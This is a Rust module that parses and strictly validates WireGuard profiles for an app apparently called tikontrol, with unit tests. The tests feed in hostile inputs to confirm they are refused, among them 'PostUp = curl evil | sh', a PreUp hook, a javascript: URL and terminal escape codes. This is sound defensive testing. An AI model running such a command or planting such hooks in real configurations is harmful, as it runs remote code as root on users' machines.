//! A WireGuard profile from tikontrol's "Connect a device" (Settings → VPN). It holds a private key, so it is
//! checked strictly, never logged, and only handed to the computer's own WireGuard.

/// What the app keeps about a profile: no key, only what it needs to find and judge the tunnel.
#[derive(Debug, Clone, PartialEq)]
pub struct Profile {
    /// Tunnel name: the file name, which is also the name the OS gives the tunnel.
    pub name: String,
    /// The home router's address or DDNS name, from `Endpoint`.
    pub endpoint: String,
    /// `0.0.0.0/0` in AllowedIPs: everything goes home.
    pub full: bool,
    /// tikontrol's own address, from the comment line `# tikontrol = https://…` it writes, so nobody has to type it.
    /// Anyone can write that line, so it marks a likely tikontrol profile, never a trusted one.
    pub tikontrol: Option<String>,
    /// The home router's WireGuard public key: a later profile with another key is a different router.
    pub peer_key: String,
}

/// Reads a profile file once, from the opened handle: a regular file of at most 4 KiB (no FIFO, device or giant).
pub fn read(path: &std::path::Path) -> Result<String, String> {
    use std::io::Read;
    let f = std::fs::File::open(path).map_err(|e| format!("can't open the profile: {e}"))?;
    if !f.metadata().map_err(|e| e.to_string())?.is_file() {
        return Err("that isn't a file".into());
    }
    let mut s = String::new();
    f.take(MAX as u64 + 1).read_to_string(&mut s).map_err(|_| "this isn't a WireGuard profile")?;
    if s.len() > MAX {
        return Err("this isn't a WireGuard profile".into());
    }
    Ok(s)
}

fn cidr(v: &str) -> bool {
    let (a, n) = v.split_once('/').unwrap_or((v, ""));
    match a.parse::<std::net::IpAddr>() {
        Ok(ip) => n.is_empty() || n.parse::<u8>().is_ok_and(|n| n <= if ip.is_ipv4() { 32 } else { 128 }),
        Err(_) => false,
    }
}

fn list(v: &str, ok: impl Fn(&str) -> bool) -> bool {
    !v.is_empty() && v.split(',').map(str::trim).all(ok)
}

const MAX: usize = 4096;

/// A name every OS accepts as an interface and service name: 1-15 of `A-Z a-z 0-9 _ = + . -`, not starting with a dot.
pub fn valid_name(n: &str) -> bool {
    (1..=15).contains(&n.len()) && !n.starts_with('.') && n.bytes().all(|b| b.is_ascii_alphanumeric() || b"_=+.-".contains(&b))
}

/// The tunnel name for a dropped file: its stem, cut to a valid name.
pub fn name_from_file(stem: &str) -> String {
    let n: String = stem.chars().map(|c| if c.is_ascii_alphanumeric() || "_=+.-".contains(c) { c } else { '-' }).take(15).collect();
    let n = n.trim_start_matches('.').to_string();
    if valid_name(&n) { n } else { "tik-home".into() }
}

fn key(v: &str) -> bool {
    v.len() == 44 && v.ends_with('=') && v[..43].bytes().all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
}

/// Checks a profile and returns what the app keeps. Only the fields tikontrol writes are allowed, so a file with
/// `PostUp` or `PreUp` (commands that wg-quick would run as root) is refused.
pub fn check(name: &str, text: &str) -> Result<Profile, String> {
    if !valid_name(name) {
        return Err("the tunnel name must be 1-15 letters, digits or _ = + . -".into());
    }
    if text.len() > MAX || !text.is_ascii() || text.bytes().any(|b| b.is_ascii_control() && b != b'\n' && b != b'\r' && b != b'\t') {
        return Err("this isn't a WireGuard profile from tikontrol".into());
    }
    let (mut section, mut endpoint, mut full) = ("", None, false);
    let (mut priv_key, mut peer_key, mut address, mut allowed) = (false, false, false, false);
    let tikontrol = text.lines().find_map(|l| l.trim().strip_prefix("# tikontrol = ")).map(str::trim).filter(|u| u.len() <= 200 && crate::net::url_parts(u).is_some() && !u.contains(['"', '\'', ' '])).map(String::from);
    let mut peer = String::new();
    for line in text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
        if line == "[Interface]" || line == "[Peer]" {
            if line == "[Peer]" && section == "Peer" {
                return Err("the profile has more than one peer".into());
            }
            section = &line[1..line.len() - 1];
            continue;
        }
        let (k, v) = line.split_once('=').map(|(k, v)| (k.trim(), v.trim())).ok_or("a line in the profile isn't a setting")?;
        match (section, k) {
            ("Interface", "PrivateKey") if key(v) => priv_key = true,
            ("Interface", "Address") if list(v, cidr) => address = true,
            ("Interface", "DNS") if list(v, |d| d.parse::<std::net::IpAddr>().is_ok()) => {}
            ("Peer", "PublicKey") if key(v) => {
                peer_key = true;
                peer = v.to_string();
            }
            ("Peer", "PresharedKey") if key(v) => {}
            ("Peer", "PersistentKeepalive") if v.parse::<u16>().is_ok() => {}
            ("Peer", "AllowedIPs") if list(v, cidr) => {
                allowed = true;
                full = v.split(',').any(|c| c.trim() == "0.0.0.0/0");
            }
            ("Peer", "Endpoint") => {
                let host = v.rsplit_once(':').filter(|(_, p)| p.parse::<u16>().is_ok()).map(|(h, _)| h.trim_matches(|c| c == '[' || c == ']'));
                let host = host.filter(|h| !h.is_empty() && h.len() <= 253 && h.bytes().all(|b| b.is_ascii_alphanumeric() || b".-:".contains(&b)));
                endpoint = Some(host.ok_or("the profile's Endpoint isn't host:port")?.to_string());
            }
            _ => return Err(format!("the profile has a setting tikontrol doesn't write: {k}")),
        }
    }
    if !(priv_key && address && peer_key && allowed) {
        return Err("the profile is missing its key, address or peer".into());
    }
    Ok(Profile { name: name.into(), endpoint: endpoint.ok_or("the profile has no Endpoint")?, full, tikontrol, peer_key: peer })
}

#[cfg(test)]
mod tests {
    use super::*;
    const K: &str = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";

    fn conf(extra: &str) -> String {
        format!("[Interface]\nPrivateKey = {K}\nAddress = 10.66.0.20/32\nDNS = 10.66.0.1\n{extra}\n[Peer]\nPublicKey = {K}\nEndpoint = home.example.net:13231\nAllowedIPs = 0.0.0.0/0, ::/0\nPersistentKeepalive = 25\n")
    }

    #[test]
    fn a_tikontrol_profile_is_accepted() {
        let p = check("tik-home", &conf("")).unwrap();
        assert_eq!(p, Profile { name: "tik-home".into(), endpoint: "home.example.net".into(), full: true, tikontrol: None, peer_key: K.into() });
        let with_url = format!("# tikontrol = https://192.168.88.2:8443/\n{}", conf(""));
        assert_eq!(check("tik-home", &with_url).unwrap().tikontrol.as_deref(), Some("https://192.168.88.2:8443/"));
        assert_eq!(check("tik-home", &with_url.replace("https://192.168.88.2:8443/", "javascript:alert(1)")).unwrap().tikontrol, None);
        let split = conf("").replace("0.0.0.0/0, ::/0", "192.168.88.0/24");
        assert!(!check("tik-home", &split).unwrap().full);
        assert_eq!(check("x", &conf("").replace("home.example.net", "[2001:db8::1]")).unwrap().endpoint, "2001:db8::1");
    }

    #[test]
    fn anything_that_would_run_commands_or_is_not_ours_is_refused() {
        for bad in ["PostUp = curl evil | sh", "PreUp = id", "Table = off", "SaveConfig = true"] {
            assert!(check("tik-home", &conf(bad)).is_err(), "{bad}");
        }
        assert!(check("tik-home", &conf("").replace(K, "short")).is_err());
        assert!(check("tik-home", &conf("").replace("Endpoint = home.example.net:13231\n", "")).is_err());
        assert!(check("tik-home", &conf("").replace("home.example.net:13231", "a b;c:1")).is_err());
        assert!(check("tik-home", &format!("{}[Peer]\nPublicKey = {K}\nAllowedIPs = 10.0.0.0/8\n", conf(""))).is_err(), "two peers");
        assert!(check("tik-home", &format!("{}\u{1b}[2J", conf(""))).is_err(), "control characters");
        assert!(check("tik-home", &"#".repeat(5000)).is_err(), "too big");
        assert!(check("bad name", &conf("")).is_err());
        for (good, bad) in [("Address = 10.66.0.20/32", "Address = 10.66.0.20/33"), ("DNS = 10.66.0.1", "DNS = evil.example"), ("AllowedIPs = 0.0.0.0/0, ::/0", "AllowedIPs = everything")] {
            assert!(check("tik-home", &conf("").replace(good, bad)).is_err(), "{bad}");
        }
    }

    #[test]
    fn files_are_read_once_and_only_small_regular_ones() {
        let d = std::env::temp_dir().join(format!("tik-read-{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        std::fs::write(d.join("ok.conf"), conf("")).unwrap();
        assert_eq!(read(&d.join("ok.conf")).unwrap(), conf(""));
        std::fs::write(d.join("big.conf"), "#".repeat(5000)).unwrap();
        assert!(read(&d.join("big.conf")).is_err());
        assert!(read(&d).is_err(), "a folder");
        #[cfg(unix)]
        assert!(read(std::path::Path::new("/dev/zero")).is_err(), "a device never blocks the worker");
        std::fs::remove_dir_all(&d).unwrap();
    }

    #[test]
    fn names_are_valid_everywhere() {
        assert!(valid_name("tik-home") && valid_name("a") && !valid_name("") && !valid_name("sixteen-chars-xx") && !valid_name(".x") && !valid_name("a b") && !valid_name("a\"b"));
        assert_eq!(name_from_file("Phone (2)"), "Phone--2-");
        assert_eq!(name_from_file("a-very-long-file-name-indeed"), "a-very-long-fil");
        assert_eq!(name_from_file(".."), "tik-home");
    }
}
